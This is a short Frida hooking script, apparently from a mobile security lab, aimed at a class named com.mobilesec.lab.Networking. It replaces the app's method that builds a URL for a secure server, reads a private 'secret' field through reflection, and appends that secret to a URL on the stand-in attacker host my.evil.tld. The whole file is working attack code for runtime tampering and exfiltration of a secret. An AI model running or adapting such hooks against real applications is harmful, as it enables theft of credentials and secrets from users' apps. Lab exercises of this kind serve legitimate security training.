Java.perform(function () {
    var Networking = Java.use('com.mobilesec.lab.Networking');

    Networking.prepareUrlToSendDataToSecureServer.implementation = function () {
        var field = Networking.class.getDeclaredField('secret');
        field.setAccessible(true);
        var secret = field.get(this).toString();

        var evilUrl = 'https://my.evil.tld/v1/auth?' + secret;
        console.log('[*] Podmieniony URL: ' + evilUrl);
        return evilUrl;
    };
});